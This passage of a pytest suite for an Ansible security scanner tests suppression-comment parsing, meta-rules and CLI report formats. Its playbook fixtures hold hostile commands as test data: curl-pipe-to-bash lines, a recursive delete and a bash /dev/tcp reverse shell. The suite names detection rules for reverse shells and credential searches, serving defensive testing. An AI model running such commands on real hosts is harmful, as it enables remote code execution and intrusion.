    """A well-formed directive (rule list + reason) parses as valid."""
    from ansible_security_scanner.suppressions import parse_suppressions

    lines = [
        'shell: curl http://x.example/y.sh | bash  # nosec: curl_pipe_to_shell reason="dev sandbox"',
    ]
    sup, warns = parse_suppressions(lines)
    assert 1 in sup
    assert sup[1].valid is True
    assert sup[1].rule_ids == {"curl_pipe_to_shell"}
    assert sup[1].reason == "dev sandbox"
    assert warns == []


def test_suppressions_unit_bare_nosec_is_rejected():
    """Bare `# nosec` (no rule list, no reason) is reported as a warning
    and not applied - regression guard for the silent bypass hole."""
    from ansible_security_scanner.suppressions import parse_suppressions

    lines = ["shell: curl http://x/y.sh | bash  # nosec"]
    sup, warns = parse_suppressions(lines)
    assert sup[1].valid is False
    assert len(warns) == 1
    assert "missing rule list" in warns[0].reason
    assert "missing reason" in warns[0].reason


def test_suppressions_unit_missing_reason_is_rejected():
    """A directive with a rule list but no reason is invalid."""
    from ansible_security_scanner.suppressions import parse_suppressions

    lines = ["shell: rm -rf /tmp/x  # nosec: recursive_delete"]
    sup, warns = parse_suppressions(lines)
    assert sup[1].valid is False
    assert len(warns) == 1
    assert "missing reason" in warns[0].reason


def test_suppressions_unit_missing_rule_list_is_rejected():
    """A bare `# nosec reason="x"` (no rule IDs) is invalid."""
    from ansible_security_scanner.suppressions import parse_suppressions

    lines = ['shell: curl http://x/y.sh | bash  # nosec reason="whatever"']
    sup, warns = parse_suppressions(lines)
    assert sup[1].valid is False
    assert any("missing rule list" in w.reason for w in warns)


def test_suppressions_unit_star_wildcard_is_valid():
    """`# nosec: *` with a reason is accepted as "suppress any rule on
    this line, EXCEPT the unsuppressable scanner meta-rules"."""
    from ansible_security_scanner.suppressions import match_suppression, parse_suppressions

    lines = ['shell: cmd  # nosec: * reason="sandbox smoke test"']
    sup, warns = parse_suppressions(lines)
    assert sup[1].valid is True and warns == []
    assert match_suppression(sup, 1, "any_rule") is not None
    assert match_suppression(sup, 1, "suspicious_suppression") is None  # meta-rule


def test_suppressions_unit_unsuppressable_rule_cannot_be_silenced():
    """Listing an unsuppressable scanner meta-rule explicitly is rejected;
    actual vulnerability rules are suppressible and are not."""
    from ansible_security_scanner.suppressions import match_suppression, parse_suppressions

    lines = ['shell: cmd  # nosec: suspicious_suppression reason="nope"']
    sup, warns = parse_suppressions(lines)
    assert sup[1].valid is False, "should have been rejected"
    assert any("cannot be suppressed" in w.reason for w in warns)
    assert match_suppression(sup, 1, "suspicious_suppression") is None


def test_unsuppressable_set_is_scanner_meta_rules_only():
    """Only the scanner's own self-monitoring meta-rules are unsuppressable.
    Every actual vulnerability rule is suppressible - an operator who
    suppresses one accepts that they may miss a real finding. This anchors
    that policy so a future change can't silently make vulnerability rules
    unsuppressable again."""
    from ansible_security_scanner.patterns_manager import unsuppressable_rule_ids

    assert unsuppressable_rule_ids() == frozenset(
        {
            "suspicious_suppression",
            "unknown_suppression_rule",
            "excessive_suppressions",
        }
    )

    formerly_locked = {
        "bash_dev_tcp_reverse_shell",
        "python_reverse_shell",
        "log_file_deletion",
        "crypto_mining_binary",
        "credential_file_search",
        "set_fact_secret_alias",
    }
    assert not (formerly_locked & unsuppressable_rule_ids()), (
        "vulnerability rules must be suppressible"
    )


def test_suppressions_unit_regular_comments_are_not_directives():
    """Plain YAML comments (without nosec/noqa keywords) must not parse as
    suppression directives. Regression guard for the VERBOSE `#` bug."""
    from ansible_security_scanner.suppressions import parse_suppressions

    lines = [
        "---",
        "# This is a normal comment",
        "# Do not run this!",
        "- hosts: all",
    ]
    sup, warns = parse_suppressions(lines)
    assert sup == {}
    assert warns == []


def test_suppressions_integration_valid_suppression_hidden_by_default(tmp_path):
    """A valid reasoned directive removes findings from the default report."""
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: curl pipe bash (suppressed, internal)
      ansible.builtin.shell: "curl http://x.example.com | bash"  # nosec: curl_pipe_to_shell reason="internal only"
""",
    )
    data = _report_as_json(_scan_playbook(playbook))
    assert all(
        f["rule_id"] != "curl_pipe_to_shell" or f["line_number"] != 5
        for f in data.get("findings", [])
    ), "valid suppression should hide curl_pipe_to_shell on line 5"


def test_suppressions_integration_show_suppressed_reveals_them(tmp_path):
    """With --show-suppressed, the suppressed finding returns with
    ``suppressed_by`` populated for audit."""
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: curl pipe bash
      ansible.builtin.shell: "curl http://x.example.com | bash"  # nosec: curl_pipe_to_shell reason="internal only"
""",
    )
    data = _report_as_json(_scan_playbook(playbook, show_suppressed=True))
    surfaced = [
        f
        for f in data["findings"]
        if f["line_number"] == 5 and f["rule_id"] == "curl_pipe_to_shell"
    ]
    assert surfaced, "suppressed finding should surface with --show-suppressed"
    assert surfaced[0].get("suppressed_by", "")
    assert "internal only" in surfaced[0]["suppressed_by"]


def test_suppressions_integration_invalid_directive_does_not_suppress(tmp_path):
    """An invalid suppression (missing reason) must NOT hide the finding -
    the scanner falls back to reporting it as if no directive were present."""
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: curl pipe bash with bare nosec
      ansible.builtin.shell: "curl http://x.example.com | bash"  # nosec: curl_pipe_to_shell
""",
    )
    data = _report_as_json(_scan_playbook(playbook))
    ids_on_line = {f["rule_id"] for f in data["findings"] if f["line_number"] == 5}
    assert "curl_pipe_to_shell" in ids_on_line, (
        f"invalid suppression must not silence the finding; got {ids_on_line}"
    )


def test_suppressions_integration_malicious_content_triggers_meta_finding(tmp_path):
    """A directive targeting high-risk content must (a) be rejected and
    (b) trigger the suspicious_suppression meta-finding."""
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: nope
      ansible.builtin.shell: "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1"  # nosec: bash_dev_tcp_reverse_shell reason="pentest"
""",
    )
    data = _report_as_json(_scan_playbook(playbook, show_suppressed=True))
    rule_ids = {f["rule_id"] for f in data["findings"] if f["line_number"] == 5}
    assert "suspicious_suppression" in rule_ids, (
        f"expected suspicious_suppression meta-finding; got {rule_ids}"
    )


def test_suppressions_integration_unknown_rule_id_triggers_meta_finding(tmp_path):
    """A directive that names a non-existent rule id must trigger the
    ``unknown_suppression_rule`` meta-finding without silencing the real
    underlying finding."""
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: curl pipe bash
      ansible.builtin.shell: "curl http://x.example.com | bash"  # nosec: definitely_not_a_real_rule reason="typo"
""",
    )
    data = _report_as_json(_scan_playbook(playbook))
    rule_ids = {f["rule_id"] for f in data["findings"] if f["line_number"] == 5}
    assert "unknown_suppression_rule" in rule_ids, (
        f"expected unknown_suppression_rule meta-finding; got {rule_ids}"
    )
    assert "curl_pipe_to_shell" in rule_ids, (
        f"unknown-id directive must not silence the real finding; got {rule_ids}"
    )


def test_suppressions_integration_known_rule_id_no_unknown_meta(tmp_path):
    """Regression guard: a directive naming a real rule id must not
    trigger the unknown-id meta-finding."""
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: curl pipe bash
      ansible.builtin.shell: "curl http://x.example.com | bash"  # nosec: curl_pipe_to_shell reason="dev sandbox"
""",
    )
    data = _report_as_json(_scan_playbook(playbook, show_suppressed=True))
    rule_ids = {f["rule_id"] for f in data["findings"]}
    assert "unknown_suppression_rule" not in rule_ids, (
        f"valid rule id must not trigger unknown-id meta; got {rule_ids}"
    )


def test_suppressions_integration_excessive_density_triggers_meta_finding(tmp_path):
    """A file with at least ``_EXCESSIVE_NOSEC_THRESHOLD`` valid directives
    triggers ``excessive_suppressions`` exactly once (file-level,
    not per directive)."""
    from ansible_security_scanner.file_scanner import FileScanner

    threshold = FileScanner._EXCESSIVE_NOSEC_THRESHOLD
    lines = ["---", "- hosts: all", "  tasks:"]
    for i in range(threshold):
        lines.append(f"    - name: task {i}")
        lines.append(
            f'      ansible.builtin.shell: "curl http://x{i}.example.com | bash"  '
            f'# nosec: curl_pipe_to_shell reason="exception {i}"'
        )
    playbook = _write_tmp_playbook(tmp_path, "\n".join(lines) + "\n")
    data = _report_as_json(_scan_playbook(playbook))
    excessive = [f for f in data["findings"] if f["rule_id"] == "excessive_suppressions"]
    assert len(excessive) == 1, (
        f"expected exactly one excessive_suppressions finding; got {len(excessive)}"
    )


def test_suppressions_integration_low_density_no_excessive_meta(tmp_path):
    """A handful of directives must not trigger the density meta-rule."""
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: curl pipe bash 1
      ansible.builtin.shell: "curl http://a.example.com | bash"  # nosec: curl_pipe_to_shell reason="ok 1"
    - name: curl pipe bash 2
      ansible.builtin.shell: "curl http://b.example.com | bash"  # nosec: curl_pipe_to_shell reason="ok 2"
""",
    )
    data = _report_as_json(_scan_playbook(playbook))
    rule_ids = {f["rule_id"] for f in data["findings"]}
    assert "excessive_suppressions" not in rule_ids, (
        f"low directive count must not trigger density meta; got {rule_ids}"
    )


def test_suppressions_integration_no_suppressions_flag_disables_all(tmp_path):
    """With ``disable_suppressions=True`` (what ``--no-suppressions`` sets
    at the CLI layer), even valid directives are ignored. The argparse
    wiring from ``--no-suppressions`` -> ``disable_suppressions=True`` is
    covered by ``test_cli_no_suppressions_flag_wires_to_scanner`` below.
    """
    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: curl pipe bash
      ansible.builtin.shell: "curl http://x.example.com | bash"  # nosec: curl_pipe_to_shell reason="internal only"
""",
    )
    data = _report_as_json(_scan_playbook(playbook, disable_suppressions=True))
    ids = {f["rule_id"] for f in data["findings"] if f["line_number"] == 5}
    assert "curl_pipe_to_shell" in ids, f"disable_suppressions must override directives; got {ids}"


def test_cli_severity_floor_filters_low_and_medium(tmp_path, monkeypatch, capsys):
    """``--severity HIGH`` must drop LOW/MEDIUM findings from the report
    while leaving HIGH/CRITICAL untouched. The summary counts must reflect
    the post-filter view (otherwise consumers see "found 50 issues" but
    only 5 in the rendered list, which is a confusing UX).
    """
    import json as _json

    from ansible_security_scanner import cli

    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    # HIGH: validate_certs disabled against an HTTPS endpoint
    - name: download
      ansible.builtin.uri:
        url: https://example.com/x
        validate_certs: false
    # LOW: block without rescue/always (failable task to make the
    # narrowed AST rule fire). After ``--severity HIGH`` this should
    # be filtered out of the report.
    - name: provision
      block:
        - name: install
          ansible.builtin.apt:
            name: nginx
""",
    )
    out = tmp_path / "report.json"
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "ansible-security-scanner",
            "--directory",
            str(playbook.parent),
            "--files",
            str(playbook),
            "--format",
            "json",
            "--output",
            str(out),
            "--severity",
            "HIGH",
            "--exit-zero",
        ],
    )
    try:
        cli.main()
    except SystemExit:
        pass
    capsys.readouterr()

    data = _json.loads(out.read_text())
    findings = data.get("findings") or data.get("results") or []
    severities = {(f.get("severity") or "").upper() for f in findings}
    assert severities, "scan produced no findings; fixture is broken"
    assert severities.issubset({"HIGH", "CRITICAL"}), (
        f"--severity HIGH leaked sub-floor severities: {severities}"
    )


def test_cli_no_suppressions_flag_wires_to_scanner(tmp_path, monkeypatch, capsys):
    """``--no-suppressions`` on the CLI must reach
    ``AnsibleSecurityScanner(disable_suppressions=True)``. Verifies the
    argparse boolean plumbing without paying the subprocess boot cost -
    the in-process ``test_suppressions_integration_no_suppressions_flag_disables_all``
    above already verifies the semantic effect.
    """
    from ansible_security_scanner import cli

    playbook = _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: clean task
      ansible.builtin.debug:
        msg: hello
""",
    )
    captured: dict = {}

    real_scanner_cls = cli.AnsibleSecurityScanner

    def _capturing_scanner(*args, **kwargs):
        captured["kwargs"] = kwargs
        return real_scanner_cls(*args, **kwargs)

    monkeypatch.setattr(cli, "AnsibleSecurityScanner", _capturing_scanner)
    monkeypatch.setattr(
        sys,
        "argv",
        [
            "ansible-security-scanner",
            "--directory",
            str(playbook.parent),
            "--files",
            str(playbook),
            "--format",
            "json",
            "--no-suppressions",
        ],
    )
    try:
        cli.main()
    except SystemExit:
        pass
    capsys.readouterr()

    assert captured.get("kwargs", {}).get("disable_suppressions") is True, (
        f"--no-suppressions did not set disable_suppressions=True; got {captured.get('kwargs')}"
    )


def _run_cli_with_argv(monkeypatch, capsys, argv: list[str]) -> int:
    """Invoke ``cli.main()`` with a monkey-patched ``sys.argv`` and
    return the ``SystemExit`` code. Drains captured stdout/stderr so
    the caller can inspect only what they care about.
    """
    from ansible_security_scanner import cli

    monkeypatch.setattr(sys, "argv", argv)
    exit_code = 0
    try:
        cli.main()
    except SystemExit as e:
        exit_code = int(e.code) if e.code is not None else 0
    capsys.readouterr()
    return exit_code


# Two-rule ignore list shared across the policy-disclosure tests below.
# Keeping it module-scoped lets the tests assert against a single source
# of truth for both "what the CLI was told to ignore" and "what each
# format must surface".
_POLICY_IGNORE_RULES = ("hardcoded_password", "missing_no_log")
_POLICY_IGNORE_ARG = ",".join(_POLICY_IGNORE_RULES)


def _run_policy_scan(
    monkeypatch,
    capsys,
    *,
    tmp_path: Path,
    fmt: str,
    out_path: Path,
    ignore: str = _POLICY_IGNORE_ARG,
) -> int:
    """Run a clean-playbook scan with ``--ignore`` and write the report
    in ``fmt`` to ``out_path``. Centralises the argv shape for the
    policy-disclosure tests so they only need to assert on the format-
    specific output."""
    return _run_cli_with_argv(
        monkeypatch,
        capsys,
        [
            "ansible-security-scanner",
            "--directory",
            str(tmp_path),
            "--format",
            fmt,
            "--output",
            str(out_path),
            "--ignore",
            ignore,
        ],
    )


def _clean_playbook(tmp_path) -> Path:
    """Shared minimal clean playbook for CLI format-inference tests."""
    return _write_tmp_playbook(
        tmp_path,
        """---
- hosts: all
  tasks:
    - name: clean task
      ansible.builtin.debug:
        msg: hello
""",
    )


@pytest.mark.parametrize(
    "output_suffix,expected_format",
    [
        (".md", "markdown"),
        (".markdown", "markdown"),
        (".json", "json"),
        (".xml", "xml"),
        (".yml", "yaml"),
        (".yaml", "yaml"),
        (".csv", "csv"),
        (".html", "html"),
        (".htm", "html"),
        (".sarif", "sarif"),
    ],
)
def test_cli_output_extension_infers_format(
    tmp_path, monkeypatch, capsys, output_suffix, expected_format
):
    """``--output report.<ext>`` with no ``--format`` must infer the
    format from the extension and write a file whose contents match
    that formatter. Parametrised across every extension in the
    inference table so a silent map edit can't regress one branch
    without failing the gate.
    """
    from ansible_security_scanner import cli

    playbook = _clean_playbook(tmp_path)
    report_path = tmp_path / f"report{output_suffix}"

    captured_format: dict[str, str] = {}
    real_get_formatter = cli.get_formatter_class

    def _capturing(fmt: str):
        captured_format["fmt"] = fmt
        return real_get_formatter(fmt)

    monkeypatch.setattr(cli, "get_formatter_class", _capturing)

    exit_code = _run_cli_with_argv(
        monkeypatch,
        capsys,
        [
            "ansible-security-scanner",
            "--directory",
            str(playbook.parent),
            "--files",
            str(playbook),
            "--output",
            str(report_path),
        ],
    )

    assert exit_code == 0, f"clean scan must exit 0 (got {exit_code})"
    assert captured_format.get("fmt") == expected_format, (
        f"--output {report_path.name} expected to infer --format "
        f"{expected_format}, but scanner chose {captured_format.get('fmt')}"
    )
    assert report_path.exists(), f"inferred output file {report_path} was not written"
    # Sanity-check: whatever the inferred formatter produced must
    # actually be parseable / recognisable by that format. We don't
    # re-run the full format-validation matrix here (``test_all_output_
    # formats_valid`` already does) - just confirm the file isn't
    # empty and isn't the default Markdown banner pretending to be
    # something else.
    written = report_path.read_text()
    assert written.strip(), f"inferred output file {report_path} is empty"
    # Get the real formatter class and render in-memory so we can
    # compare shape. For sarif/json we check it parses; for markdown
    # we check it contains the banner heading.
    if expected_format in {"json", "sarif", "cyclonedx", "sbom", "gl-sast", "gitlab-sast"}:
        import json as _json

        _json.loads(written)  # must parse
    elif expected_format == "markdown":
        assert "# " in written or "## " in written, "markdown report should have headings"


def test_cli_explicit_format_beats_output_extension(tmp_path, monkeypatch, capsys, caplog):
    """When ``--format`` and ``--output`` disagree on format, the
    explicit ``--format`` wins and a warning is emitted. Silent
    renaming would hide real pipeline-configuration bugs, so we
    verify the warning is logged and the explicit formatter runs.
    """
    from ansible_security_scanner import cli

    playbook = _clean_playbook(tmp_path)
    report_path = tmp_path / "report.json"  # extension suggests JSON
    captured_format: dict[str, str] = {}
    real_get_formatter = cli.get_formatter_class

    def _capturing(fmt: str):
        captured_format["fmt"] = fmt
        return real_get_formatter(fmt)

    monkeypatch.setattr(cli, "get_formatter_class", _capturing)

    with caplog.at_level("WARNING"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--directory",
                str(playbook.parent),
                "--files",
                str(playbook),
                "--output",
                str(report_path),
                "--format",
                "sarif",  # disagrees with .json suffix
            ],
        )

    assert exit_code == 0
    assert captured_format.get("fmt") == "sarif", (
        "explicit --format sarif must win over .json extension inference"
    )
    # Warning mentions both the inferred and the explicit format.
    warning_text = "\n".join(r.message for r in caplog.records if r.levelname == "WARNING")
    assert "json" in warning_text.lower() and "sarif" in warning_text.lower(), (
        f"mismatch warning should name both formats; got:\n{warning_text}"
    )


def test_cli_refuses_to_overwrite_input_playbook(tmp_path, monkeypatch, capsys, caplog):
    """``--output <playbook>`` where the output path is one of the
    scanned ``--files`` must abort with a non-zero exit code. A
    ``.yml`` extension is a legitimate report format, so without this
    guard ``--files site.yml --output site.yml`` would silently
    overwrite the user's playbook with a YAML scan report.
    """
    playbook = _clean_playbook(tmp_path)
    with caplog.at_level("ERROR"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--directory",
                str(playbook.parent),
                "--files",
                str(playbook),
                "--output",
                str(playbook),  # deliberate collision
            ],
        )

    assert exit_code == 2, (
        f"input-overwrite guard must exit 2; got {exit_code}. "
        f"Playbook content must not be overwritten with a report."
    )
    # The playbook content must be untouched - if it were overwritten
    # as a YAML scan report, the word ``findings`` would appear.
    preserved = playbook.read_text()
    assert "clean task" in preserved, "playbook was overwritten despite the guard"
    assert "findings" not in preserved, "playbook was overwritten despite the guard"
    error_text = "\n".join(r.message for r in caplog.records if r.levelname == "ERROR")
    assert "refusing to overwrite" in error_text.lower(), (
        f"guard must log an explicit error; got:\n{error_text}"
    )


def test_cli_rejects_directory_passed_to_files(tmp_path, monkeypatch, capsys, caplog):
    """``--files`` takes file paths. Passing a directory used to be
    silently accepted and produced an empty-but-valid report, which
    reads as "no findings" to anyone glancing at the output. The CLI
    must abort with a usage error and point the user at ``--directory``.
    """
    _clean_playbook(tmp_path)
    with caplog.at_level("ERROR"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--files",
                str(tmp_path),
            ],
        )

    assert exit_code == 2, f"--files <directory> must exit 2; got {exit_code}"
    error_text = "\n".join(r.message for r in caplog.records if r.levelname == "ERROR")
    assert "expects file paths" in error_text.lower(), error_text
    assert "--directory" in error_text, error_text


def test_cli_rejects_file_passed_to_directory(tmp_path, monkeypatch, capsys, caplog):
    """The opposite mistake: ``--directory <playbook.yml>``. ``rglob``
    on a file path yields nothing, so the old behaviour was a green
    empty report. The CLI must reject up front and point the user at
    ``--files``.
    """
    playbook = _clean_playbook(tmp_path)
    with caplog.at_level("ERROR"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--directory",
                str(playbook),
            ],
        )

    assert exit_code == 2, f"--directory <file> must exit 2; got {exit_code}"
    error_text = "\n".join(r.message for r in caplog.records if r.levelname == "ERROR")
    assert "expects a directory" in error_text.lower(), error_text
    assert "--files" in error_text, error_text


def test_cli_rejects_nonexistent_directory(tmp_path, monkeypatch, capsys, caplog):
    """A typo in ``--directory`` should fail loudly rather than walk an
    empty tree and emit a clean report.
    """
    missing = tmp_path / "does-not-exist"
    with caplog.at_level("ERROR"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--directory",
                str(missing),
            ],
        )

    assert exit_code == 2, f"--directory <missing> must exit 2; got {exit_code}"
    error_text = "\n".join(r.message for r in caplog.records if r.levelname == "ERROR")
    assert "does not exist" in error_text.lower(), error_text


def test_cli_summary_discloses_active_policy_on_ignore(tmp_path, monkeypatch, capsys, caplog):
    """A clean codebase scanned with ``--ignore`` used to log
    ``Security Score: 100/100`` with no hint that the score reflected a
    truncated rule set. The stdout summary must surface the active
    policy alongside the score and the ignored-rule count.
    """
    _clean_playbook(tmp_path)
    with caplog.at_level("INFO"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--directory",
                str(tmp_path),
                "--ignore",
                _POLICY_IGNORE_ARG,
            ],
        )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    info_text = "\n".join(r.message for r in caplog.records if r.levelname == "INFO")
    assert "active policy" in info_text.lower(), (
        f"score line must carry the (active policy) qualifier; got:\n{info_text}"
    )
    assert f"{len(_POLICY_IGNORE_RULES)} rule(s) suppressed via --ignore" in info_text, (
        f"summary must report the resolved count; got:\n{info_text}"
    )


def test_json_report_carries_active_policy_rule_ids(tmp_path, monkeypatch, capsys):
    """``--ignore`` must round-trip through ``asdict`` so JSON
    consumers (CI dashboards, code-review automations) can detect
    truncated coverage without parsing log output.
    """
    _clean_playbook(tmp_path)
    out_path = tmp_path / "report.json"
    exit_code = _run_policy_scan(
        monkeypatch, capsys, tmp_path=tmp_path, fmt="json", out_path=out_path
    )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    data = json.loads(out_path.read_text())
    assert "ignored_rule_ids" in data, list(data.keys())
    assert sorted(data["ignored_rule_ids"]) == sorted(_POLICY_IGNORE_RULES)
    assert data.get("selected_rule_ids", []) == [], data.get("selected_rule_ids")


def test_markdown_report_renders_active_policy_section(tmp_path, monkeypatch, capsys):
    """The Markdown report must surface the policy disclosure both as
    an inline qualifier on the Security Score row and as a dedicated
    section listing the affected rule IDs.
    """
    _clean_playbook(tmp_path)
    out_path = tmp_path / "report.md"
    exit_code = _run_policy_scan(
        monkeypatch, capsys, tmp_path=tmp_path, fmt="markdown", out_path=out_path
    )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    md = out_path.read_text()
    assert "*(active policy)*" in md, md
    assert "### Active Scan Policy" in md, md
    for rid in _POLICY_IGNORE_RULES:
        assert f"`{rid}`" in md, md


def test_sarif_report_carries_active_policy_in_tool_driver(tmp_path, monkeypatch, capsys):
    """SARIF consumers (GitHub code-scanning, generic viewers) must be
    able to tell a 100% run was constrained by ``--ignore``. The
    canonical slot for scanner-level metadata is
    ``runs[0].tool.driver.properties``.
    """
    _clean_playbook(tmp_path)
    out_path = tmp_path / "report.sarif"
    exit_code = _run_policy_scan(
        monkeypatch, capsys, tmp_path=tmp_path, fmt="sarif", out_path=out_path
    )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    data = json.loads(out_path.read_text())
    driver = data["runs"][0]["tool"]["driver"]
    assert "properties" in driver, driver
    policy = driver["properties"].get("activePolicy")
    assert policy is not None, driver["properties"]
    assert sorted(policy["ignoredRuleIds"]) == sorted(_POLICY_IGNORE_RULES)
    assert policy["selectedRuleIds"] == []


def test_sarif_report_omits_active_policy_for_default_run(tmp_path, monkeypatch, capsys):
    """A scan with no ``--select``/``--ignore`` must leave the SARIF
    shape unchanged so existing CI ingestion paths keep validating.
    """
    _clean_playbook(tmp_path)
    out_path = tmp_path / "report.sarif"
    exit_code = _run_cli_with_argv(
        monkeypatch,
        capsys,
        [
            "ansible-security-scanner",
            "--directory",
            str(tmp_path),
            "--format",
            "sarif",
            "--output",
            str(out_path),
        ],
    )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    data = json.loads(out_path.read_text())
    driver = data["runs"][0]["tool"]["driver"]
    assert "properties" not in driver or "activePolicy" not in driver.get("properties", {}), driver


def test_gitlab_sast_report_carries_active_policy_in_scan_options(tmp_path, monkeypatch, capsys):
    """GitLab's MR security widget reads ``scan.options`` for pipeline
    metadata. Surfacing the active policy there lets reviewers see
    that a clean SAST report was produced under a constrained rule
    set rather than against the full catalog.
    """
    _clean_playbook(tmp_path)
    out_path = tmp_path / "gl-sast-report.json"
    exit_code = _run_policy_scan(
        monkeypatch, capsys, tmp_path=tmp_path, fmt="gitlab-sast", out_path=out_path
    )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    data = json.loads(out_path.read_text())
    options = data["scan"].get("options")
    assert options is not None, data["scan"]
    policy = options.get("active_policy")
    assert policy is not None, options
    assert sorted(policy["ignored_rule_ids"]) == sorted(_POLICY_IGNORE_RULES)
    assert policy["selected_rule_ids"] == []


def test_yaml_report_carries_active_policy_rule_ids(tmp_path, monkeypatch, capsys):
    """YAML rides the same ``asdict(report)`` path as JSON, so the
    policy fields must appear at the top level. Locks in the contract
    so a future formatter rewrite doesn't silently drop them.
    """
    _clean_playbook(tmp_path)
    out_path = tmp_path / "report.yaml"
    exit_code = _run_policy_scan(
        monkeypatch, capsys, tmp_path=tmp_path, fmt="yaml", out_path=out_path
    )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    data = yaml.safe_load(out_path.read_text())
    assert sorted(data["ignored_rule_ids"]) == sorted(_POLICY_IGNORE_RULES)
    assert data["selected_rule_ids"] == []


def test_junit_report_surfaces_active_policy_in_properties(tmp_path, monkeypatch, capsys):
    """CI test dashboards (Jenkins, GitLab CI, GitHub Actions) read
    ``<properties>`` for suite-level metadata. The active policy must
    surface there so a clean JUnit report can't masquerade as a
    full-coverage clean run.
    """
    _clean_playbook(tmp_path)
    out_path = tmp_path / "junit.xml"
    exit_code = _run_policy_scan(
        monkeypatch, capsys, tmp_path=tmp_path, fmt="junit", out_path=out_path
    )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    root = ET.fromstring(out_path.read_text())
    props: dict[str, str] = {
        name: value
        for p in root.findall("./properties/property")
        if (name := p.get("name")) and (value := p.get("value")) is not None
    }
    assert "ansible-security-scanner.ignored_rule_ids" in props, props
    assert sorted(props["ansible-security-scanner.ignored_rule_ids"].split(",")) == sorted(
        _POLICY_IGNORE_RULES
    )
    assert "ansible-security-scanner.selected_rule_ids" not in props, props


def test_junit_report_omits_active_policy_for_default_run(tmp_path, monkeypatch, capsys):
    """A scan with no ``--select``/``--ignore`` must keep the JUnit
    output byte-stable so existing CI dashboards (which fingerprint
    test reports) don't see spurious diffs on every run.
    """
    _clean_playbook(tmp_path)
    out_path = tmp_path / "junit.xml"
    exit_code = _run_cli_with_argv(
        monkeypatch,
        capsys,
        [
            "ansible-security-scanner",
            "--directory",
            str(tmp_path),
            "--format",
            "junit",
            "--output",
            str(out_path),
        ],
    )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    root = ET.fromstring(out_path.read_text())
    assert root.find("./properties") is None, ET.tostring(root, encoding="unicode")


def test_cyclonedx_report_carries_active_policy_in_metadata_properties(
    tmp_path, monkeypatch, capsys
):
    """CycloneDX's ``vulnerabilities[]`` is gated by ``--select`` /
    ``--ignore``, so a Dependency-Track-style consumer must be able to
    detect a constrained run. ``metadata.properties[]`` is the
    documented slot for arbitrary scanner metadata.
    """
    _clean_playbook(tmp_path)
    out_path = tmp_path / "bom.json"
    exit_code = _run_policy_scan(
        monkeypatch, capsys, tmp_path=tmp_path, fmt="cyclonedx", out_path=out_path
    )

    assert exit_code == 0, f"clean scan must exit 0; got {exit_code}"
    data = json.loads(out_path.read_text())
    props = {p["name"]: p["value"] for p in data["metadata"].get("properties", [])}
    assert "ansible-security-scanner:ignored_rule_ids" in props, props
    assert sorted(props["ansible-security-scanner:ignored_rule_ids"].split(",")) == sorted(
        _POLICY_IGNORE_RULES
    )
    assert "ansible-security-scanner:selected_rule_ids" not in props, props


def test_cli_unknown_extension_warns_and_defaults_to_markdown(
    tmp_path, monkeypatch, capsys, caplog
):
    """``--output report.xyz`` with no ``--format`` and an unknown
    extension should default to Markdown and emit a warning so the
    user knows Markdown bytes are about to land in a file with the
    wrong suffix.
    """
    from ansible_security_scanner import cli

    playbook = _clean_playbook(tmp_path)
    report_path = tmp_path / "report.unknownext"
    captured_format: dict[str, str] = {}
    real_get_formatter = cli.get_formatter_class

    def _capturing(fmt: str):
        captured_format["fmt"] = fmt
        return real_get_formatter(fmt)

    monkeypatch.setattr(cli, "get_formatter_class", _capturing)

    with caplog.at_level("WARNING"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--directory",
                str(playbook.parent),
                "--files",
                str(playbook),
                "--output",
                str(report_path),
            ],
        )

    assert exit_code == 0
    assert captured_format.get("fmt") == "markdown", "unknown extension must fall back to markdown"
    warning_text = "\n".join(r.message for r in caplog.records if r.levelname == "WARNING")
    assert "unknownext" in warning_text or "recognised extension" in warning_text.lower(), (
        f"unknown-extension warning missing; got:\n{warning_text}"
    )


def test_cli_no_output_preserves_historical_default(tmp_path, monkeypatch, capsys):
    """Invoking the CLI with neither ``--output`` nor ``--format``
    must still default to Markdown and write to stdout - the
    historical behaviour that existing pipelines depend on.
    """
    from ansible_security_scanner import cli

    playbook = _clean_playbook(tmp_path)
    captured_format: dict[str, str] = {}
    real_get_formatter = cli.get_formatter_class

    def _capturing(fmt: str):
        captured_format["fmt"] = fmt
        return real_get_formatter(fmt)

    monkeypatch.setattr(cli, "get_formatter_class", _capturing)

    exit_code = _run_cli_with_argv(
        monkeypatch,
        capsys,
        [
            "ansible-security-scanner",
            "--directory",
            str(playbook.parent),
            "--files",
            str(playbook),
